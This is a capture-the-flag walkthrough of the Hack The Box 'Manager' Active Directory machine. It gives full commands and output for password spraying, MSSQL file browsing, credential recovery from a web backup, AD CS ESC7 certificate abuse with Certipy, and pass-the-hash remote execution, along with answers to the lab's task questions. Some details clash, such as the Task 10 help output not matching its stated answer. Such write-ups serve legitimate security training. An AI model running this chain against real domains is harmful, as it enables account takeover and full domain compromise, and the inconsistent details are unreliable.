# Manager

[Machine link](https://app.hackthebox.com/machines/Manager)

![Machine Badge](https://img.shields.io/badge/Machine-Manager-yellow)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-yellow)

| Property         | Value                                                         |
| ---------------- | ------------------------------------------------------------- |
| **OS**           | Windows                                                       |
| **Difficulty**   | Medium                                                        |
| **Release Date** | 2023-10-21                                                    |
| **Retire Date**  | 2024-04-16                                                    |
| **IP**           | `10.129.9.199`                                                |
| **Techniques**   | RID cycling (`netexec`), User enum (`kerbrute`), Password spraying, MSSQL `xp_dirtree`, Backup extraction, WinRM (`evil-winrm`), AD CS `ESC7` (`Certipy`), Pass-the-Hash |
| **Tags**         | `#windows` `#activedirectory` `#smb` `#ldap` `#winrm` `#adcs` |

---

## Summary

**Manager** is a medium difficulty Windows machine which hosts an Active Directory environment with AD CS (Active Directory Certificate Services), a web server, and an SQL server. The foothold involves enumerating users using RID cycling and performing a password spray attack to gain access to the MSSQL service. The `xp_dirtree` procedure is then used to explore the filesystem, uncovering a website backup in the web-root. Extracting the backup reveals credentials that are reused to WinRM to the server. Finally, the attacker escalates privileges through AD CS via ESC7 exploitation.

---

## Enumeration

### Nmap Scan

```bash
❯ nmap -sC -sV 10.129.9.199
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-31 14:07 +0100
Nmap scan report for 10.129.9.199
Host is up (0.16s latency).
Not shown: 986 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Manager
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-31 16:07:54Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: manager.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.manager.htb
| Not valid before: 2024-08-30T17:08:51
|_Not valid after:  2122-07-27T10:31:04
|_ssl-date: 2026-12-31T16:09:01+00:00; +2h59m59s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: manager.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-31T16:08:59+00:00; +2h59m59s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.manager.htb
| Not valid before: 2024-08-30T17:08:51
|_Not valid after:  2122-07-27T10:31:04
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info:
|   10.129.9.199:1433:
|     Target_Name: MANAGER
|     NetBIOS_Domain_Name: MANAGER
|     NetBIOS_Computer_Name: DC01
|     DNS_Domain_Name: manager.htb
|     DNS_Computer_Name: dc01.manager.htb
|     DNS_Tree_Name: manager.htb
|_    Product_Version: 10.0.17763
| ms-sql-info:
|   10.129.9.199:1433:
|     Version:
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
|_ssl-date: 2026-12-31T16:09:01+00:00; +2h59m59s from scanner time.
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 2026-12-31T16:05:17
|_Not valid after:  2056-12-31T16:05:17
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: manager.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.manager.htb
| Not valid before: 2024-08-30T17:08:51
|_Not valid after:  2122-07-27T10:31:04
|_ssl-date: 2026-12-31T16:09:01+00:00; +2h59m59s from scanner time.
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: manager.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-31T16:08:59+00:00; +2h59m59s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc01.manager.htb
| Not valid before: 2024-08-30T17:08:51
|_Not valid after:  2122-07-27T10:31:04
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

```bash
❯ echo "10.129.9.199 manager.htb dc01.manager.htb" | sudo tee -a /etc/hosts
10.129.9.199 manager.htb dc01.manager.htb
```

### Task 1

**What is the domain name to which Manager is the domain controller?**

```bash
❯ netexec smb 10.129.9.199
SMB         10.129.9.199    445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:manager.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

**ans:** `manager.htb`

### Task 2

**What username has the relative identifier (RID) of 1116 on Manager?**

```bash
❯ smbclient -L 10.129.9.199
Password for [WORKGROUP\dreamer]:

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        SYSVOL          Disk      Logon server share

❯ netexec smb 10.129.9.199 -u guest -p '' --rid-brute
SMB         10.129.9.199    445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:manager.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.9.199    445    DC01             [+] manager.htb\guest:
SMB         10.129.9.199    445    DC01             498: MANAGER\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.9.199    445    DC01             500: MANAGER\Administrator (SidTypeUser)
SMB         10.129.9.199    445    DC01             501: MANAGER\Guest (SidTypeUser)
SMB         10.129.9.199    445    DC01             502: MANAGER\krbtgt (SidTypeUser)
SMB         10.129.9.199    445    DC01             512: MANAGER\Domain Admins (SidTypeGroup)
SMB         10.129.9.199    445    DC01             513: MANAGER\Domain Users (SidTypeGroup)
SMB         10.129.9.199    445    DC01             514: MANAGER\Domain Guests (SidTypeGroup)
SMB         10.129.9.199    445    DC01             515: MANAGER\Domain Computers (SidTypeGroup)
SMB         10.129.9.199    445    DC01             516: MANAGER\Domain Controllers (SidTypeGroup)
SMB         10.129.9.199    445    DC01             517: MANAGER\Cert Publishers (SidTypeAlias)
SMB         10.129.9.199    445    DC01             518: MANAGER\Schema Admins (SidTypeGroup)
SMB         10.129.9.199    445    DC01             519: MANAGER\Enterprise Admins (SidTypeGroup)
SMB         10.129.9.199    445    DC01             520: MANAGER\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.9.199    445    DC01             521: MANAGER\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.9.199    445    DC01             522: MANAGER\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.9.199    445    DC01             525: MANAGER\Protected Users (SidTypeGroup)
SMB         10.129.9.199    445    DC01             526: MANAGER\Key Admins (SidTypeGroup)
SMB         10.129.9.199    445    DC01             527: MANAGER\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.9.199    445    DC01             553: MANAGER\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.9.199    445    DC01             571: MANAGER\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.9.199    445    DC01             572: MANAGER\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.9.199    445    DC01             1000: MANAGER\DC01$ (SidTypeUser)
SMB         10.129.9.199    445    DC01             1101: MANAGER\DnsAdmins (SidTypeAlias)
SMB         10.129.9.199    445    DC01             1102: MANAGER\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.9.199    445    DC01             1103: MANAGER\SQLServer2005SQLBrowserUser$DC01 (SidTypeAlias)
SMB         10.129.9.199    445    DC01             1113: MANAGER\Zhong (SidTypeUser)
SMB         10.129.9.199    445    DC01             1114: MANAGER\Cheng (SidTypeUser)
SMB         10.129.9.199    445    DC01             1115: MANAGER\Ryan (SidTypeUser)
SMB         10.129.9.199    445    DC01             1116: MANAGER\Raven (SidTypeUser)
SMB         10.129.9.199    445    DC01             1117: MANAGER\JinWoo (SidTypeUser)
SMB         10.129.9.199    445    DC01             1118: MANAGER\ChinHae (SidTypeUser)
SMB         10.129.9.199    445    DC01             1119: MANAGER\Operator (SidTypeUser)
```

**ans:** `Raven`

### Task 3

**What user on manager.htb uses their lowercase username as their password?**

We can also enumerate usernames using kerbrute

```bash
❯ kerbrute userenum /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt  --dc dc01.manager.htb -d manager.htb

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 12/31/26 - Ronnie Flathers @ropnop

2026/12/31 14:35:54 >  Using KDC(s):
2026/12/31 14:35:54 >   dc01.manager.htb:88

2026/12/31 14:35:58 >  [+] VALID USERNAME:       ryan@manager.htb
2026/12/31 14:36:04 >  [+] VALID USERNAME:       guest@manager.htb
2026/12/31 14:36:06 >  [+] VALID USERNAME:       cheng@manager.htb
2026/12/31 14:36:09 >  [+] VALID USERNAME:       raven@manager.htb
2026/12/31 14:36:24 >  [+] VALID USERNAME:       administrator@manager.htb
2026/12/31 14:36:57 >  [+] VALID USERNAME:       Ryan@manager.htb
2026/12/31 14:37:01 >  [+] VALID USERNAME:       Raven@manager.htb
2026/12/31 14:37:17 >  [+] VALID USERNAME:       operator@manager.htb
2026/12/31 14:39:51 >  [+] VALID USERNAME:       Guest@manager.htb
2026/12/31 14:39:52 >  [+] VALID USERNAME:       Administrator@manager.htb
```

We get a few unique names, then we save them

```bash
❯ cat users
2026/12/31 14:35:58 >  [+] VALID USERNAME:       ryan@manager.htb
2026/12/31 14:36:04 >  [+] VALID USERNAME:       guest@manager.htb
2026/12/31 14:36:06 >  [+] VALID USERNAME:       cheng@manager.htb
2026/12/31 14:36:09 >  [+] VALID USERNAME:       raven@manager.htb
2026/12/31 14:36:24 >  [+] VALID USERNAME:       administrator@manager.htb
2026/12/31 14:36:57 >  [+] VALID USERNAME:       Ryan@manager.htb
2026/12/31 14:37:01 >  [+] VALID USERNAME:       Raven@manager.htb
2026/12/31 14:37:17 >  [+] VALID USERNAME:       operator@manager.htb
2026/12/31 14:39:51 >  [+] VALID USERNAME:       Guest@manager.htb
2026/12/31 14:39:52 >  [+] VALID USERNAME:       Administrator@manager.htb
❯ grep 'VALID USERNAME:' users | awk '{print $NF}' | cut -d@ -f1 | tr A-Z a-z
ryan
guest
cheng
raven
administrator
ryan
raven
operator
guest
administrator

❯ nvim users
❯ cat users
ryan
guest
cheng
raven
administrator
ryan
raven
operator
guest
administrator
```

```bash
❯ netexec smb manager.htb -u users -p users --continue-on-success --no-brute
SMB         10.129.9.199    445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:manager.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.9.199    445    DC01             [-] manager.htb\ryan:ryan STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [-] manager.htb\guest:guest STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [-] manager.htb\cheng:cheng STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [-] manager.htb\raven:raven STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [-] manager.htb\administrator:administrator STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [-] manager.htb\ryan:ryan STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [-] manager.htb\raven:raven STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [+] manager.htb\operator:operator
SMB         10.129.9.199    445    DC01             [-] manager.htb\guest:guest STATUS_LOGON_FAILURE
SMB         10.129.9.199    445    DC01             [-] manager.htb\administrator:administrator STATUS_LOGON_FAILURE
```

**ans:** `operator`

### Task 4

**What is the MSSQL procedure that allows for reading files from the file system?**

```bash
❯ netexec mssql manager.htb -u operator -p operator
MSSQL       10.129.9.199    1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:manager.htb) (EncryptionReq:False)
MSSQL       10.129.9.199    1433   DC01             [+] manager.htb\operator:operator
```

```console
❯ mssqlclient.py -windows-auth manager.htb/operator:operator@manager.htb
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(DC01\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (MANAGER\Operator  guest@master)> help

    lcd {path}                 - changes the current local directory to {path}
    exit                       - terminates the server process (and this session)
    enable_xp_cmdshell         - you know what it means
    disable_xp_cmdshell        - you know what it means
    enum_db                    - enum databases
    enum_links                 - enum linked servers
    enum_impersonate           - check logins that can be impersonated
    enum_logins                - enum login users
    enum_users                 - enum current db users
    enum_owner                 - enum db owner
    exec_as_user {user}        - impersonate with execute as user
    exec_as_login {login}      - impersonate with execute as login
    xp_cmdshell {cmd}          - executes cmd using xp_cmdshell
    xp_dirtree {path}          - executes xp_dirtree on the path
    sp_start_job {cmd}         - executes cmd using the sql server agent (blind)
    use_link {link}            - linked server to use (set use_link localhost to go back to local or use_link .. to get back one step)
    ! {cmd}                    - executes a local shell cmd
    upload {from} {to}         - uploads file {from} to the SQLServer host {to}
    download {from} {to}       - downloads file from the SQLServer host {from} to {to}
    show_query                 - show query
    mask_query                 - mask query
SQL (MANAGER\Operator  guest@master)> enum_db
name     is_trustworthy_on
------   -----------------
master                   0
tempdb                   0
model                    0
msdb                     1
SQL (MANAGER\Operator  guest@master)> xp_dirtree C:\
subdirectory                depth   file
-------------------------   -----   ----
$Recycle.Bin                    1      0
Documents and Settings          1      0
inetpub                         1      0
PerfLogs                        1      0
Program Files                   1      0
Program Files (x86)             1      0
ProgramData                     1      0
Recovery                        1      0
SQL2019                         1      0
System Volume Information       1      0
Users                           1      0
Windows                         1      0
```

**ans:** `xp_dirtree`

### Task 5

**What is the full path to the website backup archive?**

```console
SQL (MANAGER\Operator  guest@master)> xp_dirtree C:\inetpub\wwwroot
subdirectory                      depth   file
-------------------------------   -----   ----
about.html                            1      1
contact.html                          1      1
css                                   1      0
images                                1      0
index.html                            1      1
js                                    1      0
service.html                          1      1
web.config                            1      1
website-backup-27-07-23-old.zip       1      1
```

**ans:** `C:\inetpub\wwwroot\website-backup-27-07-23-old.zip`

### Task 6

**What is the raven user's password?**

Now we download the backup to our local machine to view its contents

```bash
❯ wget http://manager.htb/website-backup-27-07-23-old.zip                                                                                                                                        14:57 [70/289]
--2026-12-31 14:57:32--  http://manager.htb/website-backup-27-07-23-old.zip
Resolving manager.htb (manager.htb)... 10.129.9.199
Connecting to manager.htb (manager.htb)|10.129.9.199|:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1045328 (1021K) [application/x-zip-compressed]
Saving to: ‘website-backup-27-07-23-old.zip’

website-backup-27-07-23-o 100%[====================================>]   1021K   744KB/s    in 1.4s

2026-12-31 14:57:36 (744 KB/s) - ‘website-backup-27-07-23-old.zip’ saved [1045328/1045328]

❯ unzip -l website-backup-27-07-23-old.zip
Archive:  website-backup-27-07-23-old.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
      698  2023-07-27 05:35   .old-conf.xml
     5386  2023-07-27 05:32   about.html
     5317  2023-07-27 05:32   contact.html
   192348  2019-02-13 11:17   css/bootstrap.css
     1389  2019-11-21 09:17   css/responsive.css
    11838  2020-04-29 04:43   css/style.css
     9988  2020-04-29 04:43   css/style.css.map
    10931  2020-04-29 04:43   css/style.scss
   311015  2019-11-21 05:11   images/about-img.png
   106689  2019-11-21 08:40   images/body_bg.jpg
     1156  2019-11-21 07:23   images/call.png
     1518  2019-11-21 07:24   images/call-o.png
    29975  2019-11-21 06:27   images/client.jpg
    31118  2019-11-21 06:03   images/contact-img.jpg
      698  2019-11-21 07:23   images/envelope.png
      890  2019-11-21 07:24   images/envelope-o.png
   430342  2019-11-21 04:08   images/hero-bg.jpg
      601  2019-11-21 07:23   images/location.png
      777  2019-11-21 07:24   images/location-o.png
     2160  2019-11-21 04:13   images/logo.png
     9825  2019-11-08 09:32   images/menu.png
      177  2019-11-20 03:58   images/next.png
      265  2019-11-20 03:59   images/next-white.png
    45140  2019-11-20 06:43   images/offer-img.jpg
      183  2019-11-20 03:58   images/prev.png
      260  2019-11-20 03:59   images/prev-white.png
      447  2019-11-20 08:44   images/quote.png
      914  2019-11-21 05:30   images/s-1.png
      742  2019-11-21 05:30   images/s-2.png
     1373  2019-11-21 05:30   images/s-3.png
     1388  2019-11-21 05:30   images/s-4.png
      517  2019-11-21 05:00   images/search-icon.png
    18203  2023-07-27 05:32   index.html
   131863  2020-04-29 09:00   js/bootstrap.js
    88145  2019-08-01 07:03   js/jquery-3.4.1.min.js
     7900  2023-07-27 05:32   service.html
---------                     -------
  1462176                     36 files
❯ unzip  website-backup-27-07-23-old.zip -d backup
Archive:  website-backup-27-07-23-old.zip
  inflating: backup/.old-conf.xml
  inflating: backup/about.html
  inflating: backup/contact.html
  inflating: backup/css/bootstrap.css
  inflating: backup/css/responsive.css
  inflating: backup/css/style.css
  inflating: backup/css/style.css.map
  inflating: backup/css/style.scss
  inflating: backup/images/about-img.png
  inflating: backup/images/body_bg.jpg
 extracting: backup/images/call.png
 extracting: backup/images/call-o.png
  inflating: backup/images/client.jpg
  inflating: backup/images/contact-img.jpg
 extracting: backup/images/envelope.png
 extracting: backup/images/envelope-o.png
  inflating: backup/images/hero-bg.jpg
 extracting: backup/images/location.png
 extracting: backup/images/location-o.png
 extracting: backup/images/logo.png
  inflating: backup/images/menu.png
 extracting: backup/images/next.png
 extracting: backup/images/next-white.png
  inflating: backup/images/offer-img.jpg
  inflating: backup/images/prev.png
 extracting: backup/images/prev-white.png
 extracting: backup/images/quote.png
 extracting: backup/images/s-1.png
 extracting: backup/images/s-2.png
 extracting: backup/images/s-3.png
 extracting: backup/images/s-4.png
 extracting: backup/images/search-icon.png
  inflating: backup/index.html
  inflating: backup/js/bootstrap.js
  inflating: backup/js/jquery-3.4.1.min.js
  inflating: backup/service.html
❯ cd backup
❯ cat .old-conf.xml
<?xml version="1.0" encoding="UTF-8"?>
<ldap-conf xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
   <server>
      <host>dc01.manager.htb</host>
      <open-port enabled="true">389</open-port>
      <secure-port enabled="false">0</secure-port>
      <search-base>dc=manager,dc=htb</search-base>
      <server-type>microsoft</server-type>
      <access-user>
         <user>raven@manager.htb</user>
         <password>R4v3nBe5tD3veloP3r!123</password>
      </access-user>
      <uid-attribute>cn</uid-attribute>
   </server>
   <search type="full">
      <dir-list>
         <dir>cn=Operator1,CN=users,dc=manager,dc=htb</dir>
      </dir-list>
   </search>
</ldap-conf>
```

**ans:** `R4v3nBe5tD3veloP3r!123`

### Task 7: User Flag

**Submit the flag located on the raven user's desktop.**

Now we use these credentials to log into winrm

```console
❯ evil-winrm -i manager.htb -u raven -p 'R4v3nBe5tD3veloP3r!123'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Raven\Documents> cd ..
*Evil-WinRM* PS C:\Users\Raven> cd Desktop
*Evil-WinRM* PS C:\Users\Raven\Desktop> dir


    Directory: C:\Users\Raven\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/31/2026   8:06 AM             34 user.txt


*Evil-WinRM* PS C:\Users\Raven\Desktop> type user.txt
f8b1…f4f3
```

### Task 8

**What is the name of the certificate authority on Manager?**

```bash
❯ certipy find -u raven -p 'R4v3nBe5tD3veloP3r!123' -target manager.htb -text -stdout -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: manager.htb.
[!] Use -debug to print a stacktrace
[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[!] DNS resolution failed: The DNS query name does not exist: dc01.manager.htb.
[!] Use -debug to print a stacktrace
[*] Retrieving CA configuration for 'manager-DC01-CA' via RRP
[*] Successfully retrieved CA configuration for 'manager-DC01-CA'
[*] Checking web enrollment for CA 'manager-DC01-CA' @ 'dc01.manager.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : manager-DC01-CA
    DNS Name                            : dc01.manager.htb
    Certificate Subject                 : CN=manager-DC01-CA, DC=manager, DC=htb
    Certificate Serial Number           : 5150CE6EC048749448C7390A52F264BB
    Certificate Validity Start          : 2023-07-27 10:21:05+00:00
    Certificate Validity End            : 2122-07-27 10:31:04+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : MANAGER.HTB\Administrators
      Access Rights
        Enroll                          : MANAGER.HTB\Operator
                                          MANAGER.HTB\Authenticated Users
                                          MANAGER.HTB\Raven
        ManageCa                        : MANAGER.HTB\Administrators
                                          MANAGER.HTB\Domain Admins
                                          MANAGER.HTB\Enterprise Admins
                                          MANAGER.HTB\Raven
        ManageCertificates              : MANAGER.HTB\Administrators
                                          MANAGER.HTB\Domain Admins
                                          MANAGER.HTB\Enterprise Admins
    [+] User Enrollable Principals      : MANAGER.HTB\Raven
                                          MANAGER.HTB\Authenticated Users
    [+] User ACL Principals             : MANAGER.HTB\Raven
    [!] Vulnerabilities
      ESC7                              : User has dangerous permissions.
Certificate Templates                   : [!] Could not find any certificate templates
```

**ans:** `manager-DC01-CA`

### Task 9

**What ESC vulnerability is identified in this CA's configuration having to do with the raven user?**

**ans:** `ESC7`

### Task 10

**What flag in the certipy ca command gives the Manage Certificates permission to a user?**

```bash
❯ certipy ca -h
Certipy v5.1.0 - by Oliver Lyak (ly4k)
manager options:
  -add-manager manager  Add a new manager (CA Manager) to the CA
```

**ans:** `-add-officer`

### Task 11

**What is the administrator user's NTLM hash?**

**ans:** `aad3b435b51404eeaad3b435b51404ee:ae5064c2f62317332c88629e025924ef`

### ESC7 exploitation chain

`raven` has `ManageCA` on `manager-DC01-CA` (ESC7), which allows enabling certificate templates on the CA, but **not** `ManageCertificates` — so `certipy ca -issue-request` initially fails with `Access denied: Insufficient permissions to issue certificate`. With `ManageCA` we can grant ourselves the officer (`Manage Certificates`) right, enable the `SubCA` template (which permits an arbitrary SAN), request a cert as `administrator@manager.htb`, approve our own pending request, and use the resulting PFX for PKINIT.

Prerequisites: add `10.129.9.199 manager.htb dc01.manager.htb` to `/etc/hosts` and sync the clock to the DC (`sudo timedatectl set-ntp false && sudo ntpdate 10.129.9.199`; the DC runs ~7h ahead of real UTC, otherwise `certipy auth` fails with `KRB_AP_ERR_SKEW`).

**1. Enable `SubCA` and add `raven` as a CA officer (Manage Certificates):**

```bash
❯ certipy ca -u raven@manager.htb -p 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.129.9.199 -ca manager-dc01-ca -enable-template SubCA
[*] Successfully enabled 'SubCA' on 'manager-dc01-ca'

❯ certipy ca -u raven@manager.htb -p 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.129.9.199 -ca manager-dc01-ca -add-officer raven
[*] Successfully added officer 'Raven' on 'manager-dc01-ca'
```

If LDAPS (636) hangs on this instance, force plain LDAP with simple auth for the officer change:

```bash
❯ certipy ca -u raven@manager.htb -p 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.129.9.199 -ca manager-dc01-ca \
    -ldap-scheme ldap -ldap-port 389 -ldap-simple-auth -add-officer raven
[*] Successfully added officer 'Raven' on 'manager-dc01-ca'
```

**2. Request a `SubCA` certificate with `administrator@manager.htb` as UPN.** Enrollment is denied (only Domain Admins/Enterprise Admins can directly enroll in `SubCA`), but Certipy saves the private key and prints the pending request ID:

```bash
❯ certipy req -u raven@manager.htb -p 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.129.9.199 \
    -ca manager-dc01-ca -template SubCA -upn administrator@manager.htb
[*] Requesting certificate via RPC
[*] Request ID is 22
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED
Would you like to save the private key? (y/N): y
[*] Saving private key to '22.key'
[-] Failed to request certificate
```

**3. Issue the pending request as CA officer, then retrieve it with the matching `22.key` in the same directory:**

```bash
❯ certipy ca -u raven@manager.htb -p 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.129.9.199 -ca manager-dc01-ca -issue-request 22
[*] Successfully issued certificate request ID 22

❯ certipy req -u raven@manager.htb -p 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.129.9.199 -ca manager-dc01-ca -retrieve 22
[*] Retrieving certificate with ID 22
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@manager.htb'
[*] Loaded private key from '22.key'
[*] Saving certificate and private key to 'administrator.pfx'
```

**4. Authenticate with the certificate to get the TGT and Administrator NT hash:**

```bash
❯ certipy auth -pfx administrator.pfx -domain manager.htb -dc-ip 10.129.9.199
[*] Certificate identities:
[*]     SAN UPN: 'administrator@manager.htb'
[*] Using principal: 'administrator@manager.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@manager.htb': aad3b435b51404eeaad3b435b51404ee:ae5064c2f62317332c88629e025924ef
```

### Gotchas hit along the way

- `-dc-ip 10.129.199` is a typo (missing `.9`); use `10.129.9.199`.
- The `CERTSRV_E_TEMPLATE_DENIED` on the initial `certipy req` is **expected** — the private key and request ID are what matter.
- `-issue-request` on an already-issued ID returns `CERTSRV_E_BAD_REQUESTSTATUS`; just `-retrieve <ID>` in that case.
- Deleting `<ID>.key` makes `-retrieve` save only a PEM (`administrator.crt`) with no usable PFX — start a fresh request to regenerate the key pair.
- Restore real time afterwards with `sudo timedatectl set-ntp true`.

### Root Flag

```bash
❯ nxc smb 10.129.9.199 -u Administrator -H 'ae5064c2f62317332c88629e025924ef' \
    -x 'type C:\Users\Administrator\Desktop\root.txt' --exec-method smbexec
SMB  10.129.9.199  445  DC01  [+] manager.htb\Administrator:ae5064c2f62317332c88629e025924ef (Pwn3d!)
SMB  10.129.9.199  445  DC01  [+] Executed command via smbexec
SMB  10.129.9.199  445  DC01  4cfe…f816
```
